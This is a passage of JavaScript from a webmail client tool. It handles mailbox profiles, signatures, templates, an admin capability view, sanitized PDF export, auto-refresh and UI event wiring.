    setupAutoRefreshTimer();
    renderProfileSelect();
    return true;
  }

  function addProfileFromConnection(connectionId) {
    if (!permissions.canEdit) return;
    var connection = findDiscoveredConnection(connectionId);
    if (!connection) { showToast('The connection is no longer available.', 'warning'); return; }
    if (workspaceState.mailboxProfiles.length >= WORKSPACE_MAX_PROFILES) {
      showToast('The mailbox profile limit is reached (10).', 'warning');
      return;
    }
    if (workspaceState.mailboxProfiles.some(function (profile) { return profile.connectionId === connectionId; })) {
      showToast('This connection is already linked to a profile.', 'warning');
      return;
    }
    var profileId = generateId('profile');
    var identityId = generateId('identity');
    var accountName = (connection.accountName || connection.label || 'mailbox').toLowerCase();
    var displayName = connection.label || accountName;
    var changeSaved = runWorkspaceTransaction(function () {
      workspaceState.mailboxProfiles.push({
        id: profileId,
        connectionId: connectionId,
        provider: connection.provider,
        accountName: accountName,
        displayName: displayName,
        cluster: 'A',
        defaultIdentityId: identityId,
        createdAt: nowIsoString(),
        lastVerifiedAt: ''
      });
      workspaceState.identities.push({
        id: identityId,
        mailboxProfileId: profileId,
        fromName: displayName,
        fromAddress: EMAIL_ADDRESS_PATTERN.test(accountName) ? accountName : '',
        replyTo: '',
        signatureId: getDefaultSignatureId()
      });
    });
    if (!changeSaved) return;
    renderProfileSelect();
    renderSettingsModal();
    showToast('Mailbox profile added: ' + displayName + '.', 'success');
  }

  function removeMailboxProfile(profileId) {
    if (!permissions.canEdit || workspaceState.mailboxProfiles.length <= 1) return;
    var profile = workspaceState.mailboxProfiles.find(function (candidate) { return candidate.id === profileId; });
    if (!profile) return;
    openConfirmModal({
      title: 'Remove mailbox profile?',
      bodyHtml: '<p class="wmc-confirm-text">Remove <strong>' + escapeHtmlText(profile.displayName) + '</strong> and its local drafts from this workspace? The CMS connection itself is not deleted.</p>',
      confirmLabel: 'Remove profile',
      danger: true,
      onConfirm: function () {
        var changeSaved = runWorkspaceTransaction(function () {
          workspaceState.mailboxProfiles = workspaceState.mailboxProfiles.filter(function (candidate) { return candidate.id !== profileId; });
          workspaceState.identities = workspaceState.identities.filter(function (identity) { return identity.mailboxProfileId !== profileId; });
          workspaceState.drafts = workspaceState.drafts.filter(function (draft) { return draft.mailboxProfileId !== profileId; });
          delete workspaceState.syncState[profileId];
          if (workspaceState.ui.lastMailboxProfileId === profileId) {
            workspaceState.ui.lastMailboxProfileId = workspaceState.mailboxProfiles[0] ? workspaceState.mailboxProfiles[0].id : '';
            workspaceState.ui.lastFolderPath = '';
          }
        });
        if (!changeSaved) return;
        if (activeMailboxProfileId === profileId) {
          activeMailboxProfileId = workspaceState.mailboxProfiles[0] ? workspaceState.mailboxProfiles[0].id : '';
          reloadActiveMailboxView();
        }
        renderProfileSelect();
        renderSettingsModal();
        showToast('Mailbox profile removed.', 'success');
      }
    });
  }

  function renderSignatureForm() {
    var editingSignature = workspaceState.signatures.find(function (signature) {
      return signature.id === settingsModalState.editingSignatureId;
    }) || null;
    var isEditing = !!editingSignature;
    openModal({
      kind: 'settings-signature',
      title: isEditing ? 'Edit signature' : 'Add signature',
      bodyHtml: '<div class="wmc-form-field"><label class="wmc-form-label" for="wmc-signature-name">Signature name</label>' +
          '<input id="wmc-signature-name" class="wmc-input" type="text" value="' + escapeHtmlText(editingSignature ? editingSignature.name : '') + '" placeholder="Default signature" /></div>' +
        '<div class="wmc-form-field" style="margin-top:10px;"><label class="wmc-form-label" for="wmc-signature-content">Signature HTML (unsafe markup is removed when used)</label>' +
          '<textarea id="wmc-signature-content" class="wmc-textarea" rows="7">' + escapeHtmlText(editingSignature ? editingSignature.content : '') + '</textarea></div>' +
        '<label class="wmc-check-label" style="margin-top:10px;"><input type="checkbox" id="wmc-signature-default"' + (editingSignature && editingSignature.isDefault ? ' checked="checked"' : '') + ' /> Use as default signature</label>' +
        '<p class="wmc-section-hint" style="margin-top:8px;">Limit: 20 KB per signature, 10 signatures per workspace.</p>' +
        '<div class="wmc-compose-note" id="wmc-signature-form-note" hidden></div>',
      footerHtml: '<button type="button" class="wmc-btn wmc-btn-ghost" data-settings-back="1">Back to settings</button>' +
        '<button type="button" class="wmc-btn wmc-btn-primary" data-signature-save="1">Save signature</button>',
      onOpen: function (modalBody, modalFoot) {
        var backButton = modalFoot.querySelector('[data-settings-back]');
        if (backButton) backButton.addEventListener('click', function () {
          settingsModalState.view = 'main';
          renderSettingsModal();
        });
        var saveButton = modalFoot.querySelector('[data-signature-save]');
        if (saveButton) saveButton.addEventListener('click', saveSignatureForm);
      }
    });
  }

  function saveSignatureForm() {
    if (!permissions.canEdit) { showToast('Read-only session.', 'warning'); return; }
    var name = asTrimmedString(byId('wmc-signature-name').value);
    var content = asString(byId('wmc-signature-content').value);
    var isDefaultChecked = !!(byId('wmc-signature-default') && byId('wmc-signature-default').checked);
    var formNote = byId('wmc-signature-form-note');
    if (!name) { setInlineNote(formNote, 'Add a signature name.', true); return; }
    if (!content.trim()) { setInlineNote(formNote, 'Add signature content.', true); return; }
    if (estimateWorkspaceBytes(content) > WORKSPACE_MAX_SIGNATURE_BYTES) {
      setInlineNote(formNote, 'The signature is larger than 20 KB.', true);
      return;
    }
    var editingId = settingsModalState.editingSignatureId;
    var isEditing = !!editingId && workspaceState.signatures.some(function (signature) { return signature.id === editingId; });
    if (!isEditing && workspaceState.signatures.length >= WORKSPACE_MAX_SIGNATURES) {
      setInlineNote(formNote, 'The signature limit is reached (10). Delete a signature first.', true);
      return;
    }
    var signatureId = isEditing ? editingId : generateId('signature');
    var changeSaved = runWorkspaceTransaction(function () {
      if (isDefaultChecked) workspaceState.signatures.forEach(function (signature) { signature.isDefault = false; });
      var isFirstSignature = workspaceState.signatures.length === 0 && !isEditing;
      var signatureRecord = {
        id: signatureId,
        name: name.slice(0, 80),
        format: 'html',
        content: content,
        isDefault: isDefaultChecked || isFirstSignature
      };
      var existingIndex = workspaceState.signatures.findIndex(function (signature) { return signature.id === signatureId; });
      if (existingIndex === -1) workspaceState.signatures.push(signatureRecord);
      else workspaceState.signatures[existingIndex] = signatureRecord;
      if (!workspaceState.signatures.some(function (signature) { return signature.isDefault; }) && workspaceState.signatures.length) {
        workspaceState.signatures[0].isDefault = true;
      }
    });
    if (!changeSaved) return;
    settingsModalState.view = 'main';
    settingsModalState.editingSignatureId = '';
    renderSettingsModal();
    showToast(isEditing ? 'Signature updated.' : 'Signature added.', 'success');
  }

  function makeDefaultSignature(signatureId) {
    if (!permissions.canEdit) return;
    var changeSaved = runWorkspaceTransaction(function () {
      workspaceState.signatures.forEach(function (signature) { signature.isDefault = signature.id === signatureId; });
    });
    if (!changeSaved) return;
    renderSettingsModal();
    showToast('Default signature updated.', 'success');
  }

  function requestDeleteSignature(signatureId) {
    if (!permissions.canEdit) return;
    var signature = workspaceState.signatures.find(function (candidate) { return candidate.id === signatureId; });
    if (!signature) return;
    openConfirmModal({
      title: 'Delete signature?',
      bodyHtml: '<p class="wmc-confirm-text">Delete <strong>' + escapeHtmlText(signature.name) + '</strong>? Identities that used it fall back to the default signature.</p>',
      confirmLabel: 'Delete',
      danger: true,
      onConfirm: function () {
        var changeSaved = runWorkspaceTransaction(function () {
          workspaceState.signatures = workspaceState.signatures.filter(function (candidate) { return candidate.id !== signatureId; });
          if (!workspaceState.signatures.some(function (candidate) { return candidate.isDefault; }) && workspaceState.signatures.length) {
            workspaceState.signatures[0].isDefault = true;
          }
          workspaceState.identities.forEach(function (identity) {
            if (identity.signatureId === signatureId) identity.signatureId = getDefaultSignatureId();
          });
        });
        if (!changeSaved) return;
        settingsModalState.view = 'main';
        renderSettingsModal();
        showToast('Signature deleted.', 'success');
      }
    });
  }

  function renderTemplateForm() {
    var editingTemplate = workspaceState.templates.find(function (template) {
      return template.id === settingsModalState.editingTemplateId;
    }) || null;
    var isEditing = !!editingTemplate;
    openModal({
      kind: 'settings-template',
      title: isEditing ? 'Edit template' : 'Add template',
      bodyHtml: '<div class="wmc-form-field"><label class="wmc-form-label" for="wmc-template-name">Template name</label>' +
          '<input id="wmc-template-name" class="wmc-input" type="text" value="' + escapeHtmlText(editingTemplate ? editingTemplate.name : '') + '" placeholder="Follow-up" /></div>' +
        '<div class="wmc-form-field" style="margin-top:10px;"><label class="wmc-form-label" for="wmc-template-subject">Default subject</label>' +
          '<input id="wmc-template-subject" class="wmc-input" type="text" value="' + escapeHtmlText(editingTemplate ? editingTemplate.subject : '') + '" /></div>' +
        '<div class="wmc-form-field" style="margin-top:10px;"><label class="wmc-form-label" for="wmc-template-body">Body HTML</label>' +
          '<textarea id="wmc-template-body" class="wmc-textarea" rows="7">' + escapeHtmlText(editingTemplate ? editingTemplate.bodyHtml : '') + '</textarea></div>' +
        '<p class="wmc-section-hint" style="margin-top:8px;">Limit: 20 KB per template, 30 templates per workspace.</p>' +
        '<div class="wmc-compose-note" id="wmc-template-form-note" hidden></div>',
      footerHtml: '<button type="button" class="wmc-btn wmc-btn-ghost" data-settings-back="1">Back to settings</button>' +
        '<button type="button" class="wmc-btn wmc-btn-primary" data-template-save="1">Save template</button>',
      onOpen: function (modalBody, modalFoot) {
        var backButton = modalFoot.querySelector('[data-settings-back]');
        if (backButton) backButton.addEventListener('click', function () {
          settingsModalState.view = 'main';
          renderSettingsModal();
        });
        var saveButton = modalFoot.querySelector('[data-template-save]');
        if (saveButton) saveButton.addEventListener('click', saveTemplateForm);
      }
    });
  }

  function saveTemplateForm() {
    if (!permissions.canEdit) { showToast('Read-only session.', 'warning'); return; }
    var name = asTrimmedString(byId('wmc-template-name').value);
    var subject = asTrimmedString(byId('wmc-template-subject').value);
    var bodyHtml = asString(byId('wmc-template-body').value);
    var formNote = byId('wmc-template-form-note');
    if (!name) { setInlineNote(formNote, 'Add a template name.', true); return; }
    if (!bodyHtml.trim()) { setInlineNote(formNote, 'Add template body content.', true); return; }
    if (estimateWorkspaceBytes(bodyHtml) > WORKSPACE_MAX_TEMPLATE_BYTES) {
      setInlineNote(formNote, 'The template body is larger than 20 KB.', true);
      return;
    }
    var editingId = settingsModalState.editingTemplateId;
    var isEditing = !!editingId && workspaceState.templates.some(function (template) { return template.id === editingId; });
    if (!isEditing && workspaceState.templates.length >= WORKSPACE_MAX_TEMPLATES) {
      setInlineNote(formNote, 'The template limit is reached (30). Delete a template first.', true);
      return;
    }
    var templateId = isEditing ? editingId : generateId('template');
    var changeSaved = runWorkspaceTransaction(function () {
      var templateRecord = { id: templateId, name: name.slice(0, 80), subject: subject.slice(0, 250), bodyHtml: bodyHtml };
      var existingIndex = workspaceState.templates.findIndex(function (template) { return template.id === templateId; });
      if (existingIndex === -1) workspaceState.templates.push(templateRecord);
      else workspaceState.templates[existingIndex] = templateRecord;
    });
    if (!changeSaved) return;
    settingsModalState.view = 'main';
    settingsModalState.editingTemplateId = '';
    renderSettingsModal();
    showToast(isEditing ? 'Template updated.' : 'Template added.', 'success');
  }

  function requestDeleteTemplate(templateId) {
    if (!permissions.canEdit) return;
    var template = workspaceState.templates.find(function (candidate) { return candidate.id === templateId; });
    if (!template) return;
    openConfirmModal({
      title: 'Delete template?',
      bodyHtml: '<p class="wmc-confirm-text">Delete the template <strong>' + escapeHtmlText(template.name) + '</strong>?</p>',
      confirmLabel: 'Delete',
      danger: true,
      onConfirm: function () {
        var changeSaved = runWorkspaceTransaction(function () {
          workspaceState.templates = workspaceState.templates.filter(function (candidate) { return candidate.id !== templateId; });
        });
        if (!changeSaved) return;
        settingsModalState.view = 'main';
        renderSettingsModal();
        showToast('Template deleted.', 'success');
      }
    });
  }

  /* ── Admin area (role-gated, capability-gated) ──────────── */
  function openAdminModal() {
    if (!permissions.isAdmin) { showToast('The admin area requires an admin role.', 'warning'); return; }
    if (!workspaceState) return;
    var provisioningCapabilityKeys = ['provisionDomains', 'provisionMailboxes', 'provisionAliases', 'provisionForwarding',
      'provisionAutoresponder', 'provisionQuota', 'provisionAppPasswords', 'provisionTokens', 'provisionSieve', 'provisionStats'];
    var capabilityLabels = {
      provisionDomains: 'Domains', provisionMailboxes: 'Mailboxes', provisionAliases: 'Aliases',
      provisionForwarding: 'Forwarding', provisionAutoresponder: 'Autoresponder', provisionQuota: 'Quota',
      provisionAppPasswords: 'App Passwords', provisionTokens: 'Tokens', provisionSieve: 'Sieve rules', provisionStats: 'Statistics'
    };
    var activeProfile = getActiveMailboxProfile();
    var providerId = activeProfile ? activeProfile.provider : '';
    var capabilityRowsMarkup = provisioningCapabilityKeys.map(function (capabilityKey) {
      var capability = getProviderCapability(providerId, capabilityKey);
      var statusLabel = capability.supported ? 'Available' : 'Not available';
      var reasonLabel = capability.supported
        ? ('via ' + (capability.via || providerId))
        : (CAPABILITY_REASON_MESSAGES[capability.reason] || capability.reason || 'not configured');
      return '<tr><td>' + escapeHtmlText(capabilityLabels[capabilityKey] || capabilityKey) + '</td>' +
        '<td><span class="wmc-badge ' + (capability.supported ? 'wmc-badge-ok' : 'wmc-badge-warn') + '">' + escapeHtmlText(statusLabel) + '</span></td>' +
        '<td>' + escapeHtmlText(reasonLabel) + '</td></tr>';
    }).join('');
    var connectionRowsMarkup = connectorState.connections.length ? connectorState.connections.map(function (connection) {
      return '<tr><td>' + escapeHtmlText(connection.label || connection.connectionId) + '</td>' +
        '<td>' + escapeHtmlText(connection.provider) + '</td>' +
        '<td>' + escapeHtmlText(connection.accountName || '-') + '</td>' +
        '<td><span class="wmc-badge ' + (isConnectionUsable(connection) ? 'wmc-badge-ok' : 'wmc-badge-warn') + '">' + escapeHtmlText(connection.status) + '</span></td></tr>';
    }).join('') : '<tr><td colspan="4">No external connections are available. The CMS team must add the <code>opensrs-mail</code> external connection (SSOT section 8.16.1).</td></tr>';
    var bodyHtml = '<section class="wmc-section">' +
        '<h3 class="wmc-section-title">Administrative area</h3>' +
        '<p class="wmc-section-hint">Mailbox administration is separate from mailbox content access. No mailbox password or OpenSRS credential is ever entered in this tool; the CMS connection holds the administrative credential server-side.</p>' +
        '<p class="wmc-section-hint">' + (activeProfile
          ? 'Active mailbox: <strong>' + escapeHtmlText(activeProfile.displayName) + '</strong> (provider ' + escapeHtmlText(providerId) + ').'
          : 'No active mailbox profile.') + '</p>' +
      '</section>' +
      '<section class="wmc-section">' +
        '<h3 class="wmc-section-title">Discovered external connections</h3>' +
        '<table class="wmc-table"><thead><tr><th>Label</th><th>Provider</th><th>Account</th><th>Status</th></tr></thead><tbody>' + connectionRowsMarkup + '</tbody></table>' +
      '</section>' +
      '<section class="wmc-section">' +
        '<h3 class="wmc-section-title">Provisioning capabilities (' + escapeHtmlText(activeProfile ? activeProfile.provider : 'no provider') + ')</h3>' +
        '<table class="wmc-table"><thead><tr><th>Capability</th><th>State</th><th>Reason</th></tr></thead><tbody>' + capabilityRowsMarkup + '</tbody></table>' +
        '<p class="wmc-section-hint" style="margin-top:10px;">Provisioning becomes available with group A4 once the CMS connector <code>opensrs-mail</code> exists and the OpenSRS adapter is registered. The mock provider never exposes provisioning. App Password actions will warn before adding a key that disables the main mailbox password for IMAP, POP3 and SMTP.</p>' +
      '</section>';
    openInfoModal({ title: 'Mailbox administration', bodyHtml: bodyHtml });
  }

  /* ── Print / PDF export ─────────────────────────────────── */
  function exportSelectedMessageAsPdf() {
    if (!selectedMessage) { showToast('Select a message first.', 'warning'); return; }
    if (!window.tool || typeof window.tool.requestExportPdf !== 'function') {
      showToast('PDF export is not enabled for this record (allowExportPdf is off).', 'warning');
      return;
    }
    var headers = selectedMessage.headers;
    var rawBodyHtml = selectedMessage.html || (selectedMessage.text ? plainTextToSafeHtml(selectedMessage.text) : '<p>This message has no body content.</p>');
    var sanitizedPrintHtml = sanitizeEmailHtml(rawBodyHtml, { allowRemoteImages: false }).html;
    var printDocument = '<!DOCTYPE html><html><head><meta charset="utf-8"><title>' + escapeHtmlText(headers.subject || 'Message') + '</title><style>' +
      'body{font-family:Segoe UI,system-ui,-apple-system,sans-serif;font-size:14px;line-height:1.55;color:#1e293b;padding:24px;}' +
      'h1{font-size:20px;margin:0 0 10px;}' +
      '.meta{border:1px solid #cbd5e1;border-radius:8px;padding:10px 12px;margin-bottom:16px;background:#f8fafc;font-size:12.5px;line-height:1.6;}' +
      'img{max-width:100%;height:auto;}[data-wmc-blocked-image]{display:none;}' +
      '.foot{margin-top:20px;font-size:11px;color:#64748b;}' +
      '</style></head><body>' +
      '<h1>' + escapeHtmlText(headers.subject || '(no subject)') + '</h1>' +
      '<div class="meta"><div><strong>From:</strong> ' + escapeHtmlText((headers.from.name || '') + ' <' + (headers.from.email || '') + '>') + '</div>' +
      '<div><strong>To:</strong> ' + escapeHtmlText(headers.to.map(formatRecipientForInput).join(', ')) + '</div>' +
      (headers.cc.length ? '<div><strong>Cc:</strong> ' + escapeHtmlText(headers.cc.map(formatRecipientForInput).join(', ')) + '</div>' : '') +
      '<div><strong>Date:</strong> ' + escapeHtmlText(formatFullDate(headers.date)) + '</div></div>' +
      sanitizedPrintHtml +
      '<div class="foot">Exported from the Webmail Client tool (build ' + escapeHtmlText(TOOL_BUILD) + '). Remote images are not included.</div>' +
      '</body></html>';
    var fileNameBase = 'message-' + (headers.uid || 'export') + '-' + new Date().toISOString().slice(0, 10);
    try {
      window.tool.requestExportPdf({ html: printDocument, filename: fileNameBase }, function (errorCode, exportedFile) {
        if (errorCode) { showToast('PDF export failed: ' + describeProviderError(errorCode), 'error'); return; }
        if (exportedFile && typeof exportedFile.url === 'string' && exportedFile.url) {
          openExternalUrl(exportedFile.url);
        } else {
          showToast('PDF export finished.', 'success');
        }
      });
    } catch (error) {
      showToast('PDF export could not be started.', 'error');
    }
  }

  /* ── Refresh policy (pull only, visibility aware) ───────── */
  function refreshActiveFolderSilently() {
    if (!isBooted || !workspaceState) return;
    if (composeState || isModalOpen()) return;
    if (document.visibilityState === 'hidden') return;
    var profile = getActiveMailboxProfile();
    if (!profile || !activeFolderPath) return;
    if (activeFolderRole === 'drafts') { renderList(); return; }
    loadFoldersForActiveProfile(function () { /* folder list refreshed */ });
    loadMailboxInfoForActiveProfile();
    var pageSize = workspaceState.preferences.pageSize || DEFAULT_PAGE_SIZE;
    providerCall(profile.provider, 'listMessages', {
      connectionId: profile.connectionId,
      folder: activeFolderPath,
      limit: pageSize
    }, function (errorCode, result) {
      if (errorCode) return;
      var incomingMessages = result && Array.isArray(result.messages) ? result.messages : [];
      messageHeaders = incomingMessages.map(normalizeHeaderRow).filter(Boolean);
      listCursor = result && result.nextCursor ? String(result.nextCursor) : '';
      listHasMore = !!listCursor;
      listLastRefreshedAt = Date.now();
      updateLastUpdatedLabel();
      renderList();
      if (selectedMessageUid) {
        var stillExists = messageHeaders.some(function (header) { return header.uid === selectedMessageUid; });
        if (!stillExists) {
          selectedMessageUid = '';
          selectedMessage = null;
          var appRoot = byId('wmc-app');
          if (appRoot) appRoot.classList.remove('wmc-reading');
          resetReaderToEmpty('No message selected', 'The selected message is no longer in this folder.');
        }
      }
    });
  }

  function refreshConnectorStatusQuietly() {
    discoverConnections(function () { renderProfileSelect(); });
  }

  function handleManualRefresh() {
    if (!workspaceState) return;
    if (composeState) { showToast('Finish or close the draft before refreshing.', 'warning'); return; }
    refreshConnectorStatusQuietly();
    loadFoldersForActiveProfile(function () {
      if (activeFolderRole === 'drafts') {
        renderList();
        listLastRefreshedAt = Date.now();
        updateLastUpdatedLabel();
      }
    });
    loadMailboxInfoForActiveProfile();
    if (activeFolderRole !== 'drafts' && activeFolderPath) loadMessages(true);
    showToast('Mailbox refreshed.', 'info');
  }

  function setupAutoRefreshTimer() {
    if (autoRefreshTimerHandle) {
      clearInterval(autoRefreshTimerHandle);
      autoRefreshTimerHandle = 0;
    }
    if (!workspaceState) return;
    var refreshSeconds = workspaceState.preferences.autoRefreshSeconds;
    if (!refreshSeconds || refreshSeconds < 30) return;
    autoRefreshTimerHandle = setInterval(function () {
      if (!isBooted || !workspaceState || composeState || isModalOpen()) return;
      if (document.visibilityState === 'hidden') return;
      if (selectedMessage) return;
      refreshActiveFolderSilently();
    }, refreshSeconds * 1000);
  }

  function handleVisibilityChange() {
    if (document.visibilityState !== 'visible') return;
    if (!isBooted || !workspaceState) return;
    if (composeState || isModalOpen()) return;
    if (Date.now() - listLastRefreshedAt >= DEFAULT_REFRESH_THROTTLE_MS) refreshActiveFolderSilently();
  }

  /* ── Event handlers for lists and compose editor ────────── */
  function handleMessageListClick(event) {
    var targetElement = event.target;
    if (!targetElement || !targetElement.closest) return;
    var rowElement = targetElement.closest('[data-message-uid]');
    if (!rowElement) return;
    var uidText = rowElement.getAttribute('data-message-uid');
    var flagButton = targetElement.closest('[data-row-flag]');
    if (flagButton) {
      event.stopPropagation();
      toggleFlagForUid(uidText);
      return;
    }
    var checkInput = targetElement.closest('[data-row-check]');
    if (checkInput && checkInput.tagName === 'INPUT') {
      setBulkSelectionForUid(uidText, !!checkInput.checked);
      return;
    }
    selectMessage(uidText);
  }

  function handleMessageListKeydown(event) {
    if (event.key !== 'ArrowDown' && event.key !== 'ArrowUp' && event.key !== 'Enter' && event.key !== ' ') return;
    var targetElement = event.target;
    if (!targetElement || !targetElement.closest) return;
    var rowElement = targetElement.closest('[data-message-uid]');
    if (!rowElement) return;
    if (event.key === 'ArrowDown' || event.key === 'ArrowUp') {
      event.preventDefault();
      var listContainer = byId('wmc-message-list');
      if (!listContainer) return;
      var allRows = Array.prototype.slice.call(listContainer.querySelectorAll('[data-message-uid]'));
      var currentIndex = allRows.indexOf(rowElement);
      var nextIndex = event.key === 'ArrowDown' ? Math.min(allRows.length - 1, currentIndex + 1) : Math.max(0, currentIndex - 1);
      if (allRows[nextIndex]) allRows[nextIndex].focus();
      return;
    }
    if (targetElement === rowElement) {
      event.preventDefault();
      selectMessage(rowElement.getAttribute('data-message-uid'));
    }
  }

  function handleEditorPaste(event) {
    if (!event.clipboardData) return;
    event.preventDefault();
    var plainText = event.clipboardData.getData('text/plain') || '';
    try {
      if (document.execCommand) {
        document.execCommand('insertText', false, plainText);
      } else {
        var selection = window.getSelection();
        if (selection && selection.rangeCount) {
          var range = selection.getRangeAt(0);
          range.deleteContents();
          range.insertNode(document.createTextNode(plainText));
        }
      }
    } catch (error) { /* ignore */ }
    markComposeDirty();
  }

  /* ── Static event wiring ────────────────────────────────── */
  function addClickListener(elementId, handler) {
    var element = byId(elementId);
    if (element) element.addEventListener('click', handler);
  }

  function setupEventListeners() {
    addClickListener('wmc-error-banner-dismiss', hideErrorBanner);
    addClickListener('wmc-sidebar-toggle', function () {
      var appRoot = byId('wmc-app');
      var overlay = byId('wmc-sidebar-overlay');
      if (!appRoot) return;
      var isOpen = appRoot.classList.toggle('wmc-sidebar-open');
      if (overlay) overlay.hidden = !isOpen;
    });
    addClickListener('wmc-sidebar-overlay', closeMobileSidebar);
    addClickListener('wmc-theme-btn', toggleTheme);
    addClickListener('wmc-admin-btn', openAdminModal);
    addClickListener('wmc-settings-btn', openSettingsModal);
    addClickListener('wmc-compose-btn', function () { openCompose({ mode: 'new' }); });
    addClickListener('wmc-compose-btn-top', function () { openCompose({ mode: 'new' }); });
    addClickListener('wmc-contacts-btn', openContactsModal);
    addClickListener('wmc-refresh-btn', handleManualRefresh);

    var profileSelect = byId('wmc-profile-select');
    if (profileSelect) {
      profileSelect.addEventListener('change', function () {
        if (profileSelect.value && profileSelect.value !== activeMailboxProfileId) openMailbox(profileSelect.value);
      });
    }

    var folderContainer = byId('wmc-folder-list');
    if (folderContainer) {
      folderContainer.addEventListener('click', function (event) {
        var folderButton = event.target && event.target.closest ? event.target.closest('[data-folder-path]') : null;
        if (folderButton) selectFolder(folderButton.getAttribute('data-folder-path'));
      });
    }

    var searchDebounceHandle = 0;
    var searchInput = byId('wmc-search-input');
    if (searchInput) {
      searchInput.addEventListener('input', function () {
        if (searchDebounceHandle) clearTimeout(searchDebounceHandle);
        var requestedQuery = searchInput.value;
        searchDebounceHandle = setTimeout(function () { searchDebounceHandle = 0; runSearch(requestedQuery); }, 350);
      });
      searchInput.addEventListener('keydown', function (event) {
        if (event.key !== 'Enter') return;
        event.preventDefault();
        if (searchDebounceHandle) clearTimeout(searchDebounceHandle);
        runSearch(searchInput.value);
      });
    }
    addClickListener('wmc-search-clear-btn', function () {
      var input = byId('wmc-search-input');
      if (input) input.value = '';
      runSearch('');
    });

    var selectAllBox = byId('wmc-select-all');
    if (selectAllBox) selectAllBox.addEventListener('change', function () { setSelectAllVisible(selectAllBox.checked); });
    addClickListener('wmc-bulk-toggle-read-btn', markBulkMessagesRead);
    addClickListener('wmc-bulk-toggle-flag-btn', flagBulkMessages);
    addClickListener('wmc-bulk-move-btn', function () {
      var selectedUids = Object.keys(bulkSelectedUids);
      if (selectedUids.length) openMoveModal(selectedUids);
    });
    addClickListener('wmc-bulk-delete-btn', function () {
      var selectedUids = Object.keys(bulkSelectedUids);
      if (selectedUids.length) deleteMessagesFlow(selectedUids);
    });
    addClickListener('wmc-load-more-btn', function () {
      if (!listLoading && listHasMore) loadMessages(false);
    });

    var listContainer = byId('wmc-message-list');
    if (listContainer) {
      listContainer.addEventListener('click', handleMessageListClick);
      listContainer.addEventListener('keydown', handleMessageListKeydown);
    }

    addClickListener('wmc-reply-btn', function () { if (selectedMessage) openCompose({ mode: 'reply', message: selectedMessage }); });
    addClickListener('wmc-reply-all-btn', function () { if (selectedMessage) openCompose({ mode: 'replyAll', message: selectedMessage }); });
    addClickListener('wmc-forward-btn', function () { if (selectedMessage) openCompose({ mode: 'forward', message: selectedMessage }); });
    addClickListener('wmc-star-btn', function () { if (selectedMessage) toggleFlagForUid(selectedMessage.headers.uid); });
    addClickListener('wmc-unread-btn', markSelectedMessageUnread);
    addClickListener('wmc-move-btn', function () { if (selectedMessage) openMoveModal([selectedMessage.headers.uid]); });
    addClickListener('wmc-delete-btn', function () { if (selectedMessage) deleteMessagesFlow([selectedMessage.headers.uid]); });
    addClickListener('wmc-print-btn', exportSelectedMessageAsPdf);
    addClickListener('wmc-load-remote-btn', loadRemoteImagesForCurrentMessage);
    addClickListener('wmc-back-to-list-btn', function () {
      var appRoot = byId('wmc-app');
      if (appRoot) appRoot.classList.remove('wmc-reading');
    });
    attachEmailFrameInterception(byId('wmc-email-frame'));

    addClickListener('wmc-compose-close-btn', requestCloseCompose);
    addClickListener('wmc-compose-discard-btn', discardCompose);
    addClickListener('wmc-compose-save-btn', function () { saveComposeDraft(false); });
    addClickListener('wmc-compose-send-btn', sendComposeMessage);
    addClickListener('wmc-compose-attach-btn', attachFilesToCompose);
    addClickListener('wmc-format-bold-btn', function () { applyEditorCommand('bold'); });
    addClickListener('wmc-format-italic-btn', function () { applyEditorCommand('italic'); });
    addClickListener('wmc-format-underline-btn', function () { applyEditorCommand('underline'); });
    addClickListener('wmc-format-ul-btn', function () { applyEditorCommand('insertUnorderedList'); });
    addClickListener('wmc-format-ol-btn', function () { applyEditorCommand('insertOrderedList'); });
    addClickListener('wmc-format-link-btn', insertLinkInEditor);
    addClickListener('wmc-format-clear-btn', function () { applyEditorCommand('removeFormat'); });

    var signatureSelect = byId('wmc-compose-signature-select');
    if (signatureSelect) signatureSelect.addEventListener('change', function () { applySignatureSelection(signatureSelect.value); });
    var templateSelect = byId('wmc-compose-template-select');
    if (templateSelect) templateSelect.addEventListener('change', function () { applyTemplateSelection(templateSelect.value); });

    var editor = byId('wmc-compose-editor');
    if (editor) {
      editor.addEventListener('input', markComposeDirty);
      editor.addEventListener('paste', handleEditorPaste);
    }
    var subjectInput = byId('wmc-compose-subject');
    if (subjectInput) subjectInput.addEventListener('input', markComposeDirty);

    [['wmc-compose-to', 'wmc-to-suggestions'], ['wmc-compose-cc', 'wmc-cc-suggestions'], ['wmc-compose-bcc', 'wmc-bcc-suggestions']].forEach(function (pair) {
      var recipientInput = byId(pair[0]);
      if (!recipientInput) return;
      recipientInput.addEventListener('input', function () {
        markComposeDirty();
        updateRecipientSuggestions(pair[0], pair[1]);
      });
      recipientInput.addEventListener('focus', function () {
        updateRecipientSuggestions(pair[0], pair[1]);
      });
      recipientInput.addEventListener('blur', function () {
        setTimeout(function () {
          var suggestionContainer = byId(pair[1]);
          if (suggestionContainer) suggestionContainer.hidden = true;
        }, 160);
      });
    });

    addClickListener('wmc-modal-close-btn', closeModal);
    var modalOverlay = byId('wmc-modal-overlay');
    if (modalOverlay) {
      modalOverlay.addEventListener('mousedown', function (event) {
        if (event.target === modalOverlay) closeModal();
      });
    }

    document.addEventListener('keydown', function (event) {
      if (event.key !== 'Escape') return;
      var currentModalOverlay = byId('wmc-modal-overlay');
      var composeOverlay = byId('wmc-compose-overlay');
      if (currentModalOverlay && !currentModalOverlay.hidden) { event.preventDefault(); closeModal(); return; }
      if (composeOverlay && !composeOverlay.hidden) { event.preventDefault(); requestCloseCompose(); return; }
      var appRoot = byId('wmc-app');
      if (appRoot && appRoot.classList.contains('wmc-sidebar-open')) { closeMobileSidebar(); return; }
      if (appRoot && appRoot.classList.contains('wmc-reading')) { appRoot.classList.remove('wmc-reading'); }
    });

    document.addEventListener('visibilitychange', handleVisibilityChange);
    try {
      if (window.matchMedia) {
        var darkMediaQuery = window.matchMedia('(prefers-color-scheme: dark)');
        if (darkMediaQuery.addEventListener) darkMediaQuery.addEventListener('change', function () { applyTheme(); });
        else if (darkMediaQuery.addListener) darkMediaQuery.addListener(function () { applyTheme(); });
      }
    } catch (error) { /* matchMedia optional */ }
  }

  /* ── Tool SDK subscriptions and boot ────────────────────── */
  function wireToolEvents() {
    if (!window.tool) return;
    if (typeof window.tool.onValueChange === 'function') {
      window.tool.onValueChange(function (incomingValue) { handleExternalWorkspaceValue(incomingValue); });
    }
    if (typeof window.tool.onUserChange === 'function') {
      window.tool.onUserChange(function () {
        loadCurrentUser();
        if (selectedMessage) renderReader();
        updateComposeSendState();
        renderList();
      });
    }
